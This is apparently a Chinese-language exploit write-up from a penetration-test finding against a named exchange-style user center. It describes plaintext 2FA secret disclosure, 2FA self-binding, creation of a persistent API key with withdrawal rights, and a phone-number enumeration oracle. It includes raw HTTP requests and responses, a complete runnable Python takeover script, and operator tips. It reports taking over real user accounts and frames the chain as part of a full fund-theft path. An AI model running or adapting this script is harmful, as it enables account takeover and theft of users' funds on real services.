# AEGET/Tebbit 用户中心：2FA 自绑定 + 长期 API Key 的持久化账号接管

来源：finding#12（task#1），2026-11-01 18:24–18:27 UTC 实测于 aeget.linkdevnetwork.com（dev 部署，tenantId=3）。

## 一、前置条件

1. **一个有效 JWT**（攻击者手上任何一个会话即可）。该产品取 JWT 有三条零验证路径，任选：
   - 注册链不校验短信验证码 + geetest：`/uc/p/register` → `/uc/p/login/second`，见本库 `aeget-uc-p-register-verifycode-geetest-bypass`；
   - 找回密码链不校验短信验证码：`/uc/p/reset/first` → `/uc/p/reset/second`，见本库 `aeget-uc-p-reset-second-no-phonecode-any-account-takeover`；
   - 直接登录 `POST /uc/p/login/first` → `POST /uc/p/login/second`。
2. **公共头**（缺 tenantId 会走错租户）：
   ```
   platform: web
   version: 1.0.0
   lang: en
   tenantId: 3          # dev 为 3，生产按目标租户号
   asi-uuid: <任意 UUID>
   Authorization: <JWT>
   ```
3. 前端依据（本地 chunk，可复核报文体）：
   - chunk 82 = 绑定 Google 验证器页面（bindGoogle），`onFinish` 只提交 `{googleCode}`，无其它字段；
   - chunk 66 = API Key 页面，字段为 `name / ips / asset / deal / withdraw / googleCode`。

## 二、步骤 1：取绑定用 TOTP secret（明文下发）

```http
GET /uc/u/google HTTP/1.1
Host: <target>
Authorization: <JWT>
```

```json
200 {"code":0,"msg":"success","data":"otpauth://totp/aeget%3A13900000001?secret=<32位BASE32>&issuer=aeget"}
```

**判据**：`data` 直接是可导入的 otpauth URI，secret 明文。攻击者拿到 secret 就能在本地算码，不需要接触受害者手机/验证器。
**零副作用**：该请求只生成/回显 secret，不改变账号状态 —— 可对任意真实账号先做这一发探针（`--probe-only`）。

## 三、步骤 2：本地算 TOTP 并提交绑定（无旧 2FA/短信/邮箱校验）

```python
import base64, hmac, hashlib, struct, time

def totp(secret: str, step: int = 30, digits: int = 6) -> str:
    pad = '=' * ((8 - len(secret) % 8) % 8)
    key = base64.b32decode(secret.upper() + pad)
    counter = int(time.time()) // step
    h = hmac.new(key, struct.pack('>Q', counter), hashlib.sha1).digest()
    o = h[-1] & 0x0f
    v = (struct.unpack('>I', h[o:o + 4])[0] & 0x7fffffff) % (10 ** digits)
    return str(v).zfill(digits)
```

```http
POST /uc/u/user/security/google HTTP/1.1
Host: <target>
Authorization: <JWT>
Content-Type: application/x-www-form-urlencoded

googleCode=<totp(secret)>
```

```json
200 {"code":0,"msg":"success","data":null}
```

**复核（唯一可信判据）**：

```http
GET /uc/u/user/infos HTTP/1.1
Authorization: <JWT>
```

`data.googleSecurityStatus` 由 `0` → `1` 即绑定生效。

**坑**：
- `POST /uc/u/user/security/google` **空 body 也回 `code=0`**，但 `googleSecurityStatus` 保持 0。绝不能只看 `code`，必须回读状态。
- 对**已绑定**账号再走一遍 `GET /uc/u/google` + POST 是否覆盖原绑定，未在真实用户上验证；在真实用户上只验证了「未绑定时可自绑」。

## 四、步骤 3：用同一个 TOTP 落地 withdraw=true 的长期 API Key（持久化）

```http
POST /uc/u/apiUser/add HTTP/1.1
Host: <target>
Authorization: <JWT>
Content-Type: application/x-www-form-urlencoded

id=&name=testapi01&ips=1.1.1.1&asset=true&deal=true&withdraw=true&googleCode=<新算的 TOTP>
```

```json
200 {"code":0,"data":{"id":106,"accessKey":"<REDACTED>","secretKey":"<REDACTED>","withdraw":true,"endTime":"2027-02-01T18:27:12.883+00:00"}}
```

```http
GET /uc/u/apiUser/list HTTP/1.1
Authorization: <JWT>
```

```json
200 {"code":0,"data":{"totalCount":1,"list":[{"id":106,"accessKey":"<REDACTED>","withdraw":true}]}}
```

**判据**：`apiUser/list` 里能复核到同一 `id` / `accessKey` / `withdraw=true` / `endTime`。API Key 有效期跨年（本次到 2027-02-01），即使受害者改密、退出会话，key 仍然可用 —— 这才是「接管」而非「打一发就跑」。

**坑**：
- 该接口**只吃 form-urlencoded**。用 `application/json` 提交会回 `invalid_name`，很容易误判为字段不对。
- 同样存在「回 `code=0` 但未落库」的情形，一律以 `list` 回读为准。

## 五、配套：账号存在性 oracle（无副作用枚举）

来自同一部署的 reset 链，可先枚举再逐个接管（详见本库 `aeget-uc-p-reset-second-no-phonecode-any-account-takeover`）：

| 目标手机号状态 | `POST /uc/p/reset/second` 响应 |
| --- | --- |
| **存在** | `{"code":0,"msg":"success"}` 且改密生效 |
| **不存在** | `{"code":-1,"msg":"System error , please try again later"}` |

两种回显语义完全不同，可直接当 oracle 做批量枚举。本轮据此接管 3 个账号，其中一个为 2025-05-16 注册、`kycLevel=1` 的真实用户（`id=3000035`）。

## 六、边界与已证否（别在这里耗轮次）

- **管理面不存在**：39 条 admin/role/permission/sys 类路径带着有效 token 全部返回 55 字节
  `CommonResponse(code=-1, msg=ILLEGAL_REQUEST, data=null)`，与不带 token 的基线逐字节相同 → 该部署没有对外可达的管理面入口。
- 批量接管的账号 `userType` 均为 `2`（普通用户），未发现管理账号。想拿后台权限要换方向，别在 2FA 链上继续加码。
- 本链的价值是「持久化控制一个普通用户账号 + 提现权限 API Key」，配合提币白名单零二次验证（`aeget-withdraw-address-no-2fa-whitelist-write`）与 OTC 订单面越权（`aeget-otc-order-receipt-statistic-idor-cross-user-rw`）组成完整盗资金链。

## 七、完整脚本

```python
#!/usr/bin/env python3
# aeget_2fa_selfbind_takeover.py
# 用法: python3 aeget_2fa_selfbind_takeover.py --base https://TARGET --jwt '<JWT>' [--name testapi01] [--probe-only]
import argparse, base64, hashlib, hmac, json, struct, time, uuid, urllib.parse
import requests

def totp(secret, step=30, digits=6):
    pad = '=' * ((8 - len(secret) % 8) % 8)
    key = base64.b32decode(secret.upper() + pad)
    h = hmac.new(key, struct.pack('>Q', int(time.time()) // step), hashlib.sha1).digest()
    o = h[-1] & 0x0f
    v = (struct.unpack('>I', h[o:o + 4])[0] & 0x7fffffff) % (10 ** digits)
    return str(v).zfill(digits)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True)
    ap.add_argument('--jwt', required=True)
    ap.add_argument('--tenant', default='3')
    ap.add_argument('--name', default='testapi01')
    ap.add_argument('--probe-only', action='store_true')
    a = ap.parse_args()

    s = requests.Session()
    s.headers.update({
        'platform': 'web', 'version': '1.0.0', 'lang': 'en',
        'tenantId': a.tenant, 'asi-uuid': str(uuid.uuid4()),
        'Authorization': a.jwt, 'Accept': 'application/json',
    })
    b = a.base.rstrip('/')

    # 1) 取 secret（零副作用探针）
    r = s.get(f'{b}/uc/u/google')
    print('[1] GET /uc/u/google ->', r.status_code, r.text[:300])
    d = r.json()
    if d.get('code') != 0:
        print('[-] 拿不到 secret，检查 JWT / tenantId'); return
    uri = d['data']
    secret = urllib.parse.parse_qs(urllib.parse.urlparse(uri).query)['secret'][0]
    print('[+] secret =', secret)
    if a.probe_only:
        print('[+] 仅探针模式：该账号明文下发 2FA secret，链成立'); return

    # 2) 绑定
    r = s.post(f'{b}/uc/u/user/security/google', data={'googleCode': totp(secret)})
    print('[2] bind ->', r.status_code, r.text[:200])

    infos = s.get(f'{b}/uc/u/user/infos').json()
    st = (infos.get('data') or {}).get('googleSecurityStatus')
    print('[2] googleSecurityStatus =', st, '(必须为 1，否则绑定未生效)')
    if st != 1:
        print('[-] 绑定未生效：确认 TOTP 时间同步、字段名为 googleCode'); return

    # 3) 建 withdraw=true 的长期 API Key（必须 form-urlencoded）
    body = {'id': '', 'name': a.name, 'ips': '1.1.1.1',
            'asset': 'true', 'deal': 'true', 'withdraw': 'true',
            'googleCode': totp(secret)}
    r = s.post(f'{b}/uc/u/apiUser/add', data=body)
    print('[3] apiUser/add ->', r.status_code, r.text[:400])

    # 4) 回读复核
    r = s.get(f'{b}/uc/u/apiUser/list')
    print('[4] apiUser/list ->', r.status_code, r.text[:400])

if __name__ == '__main__':
    main()
```
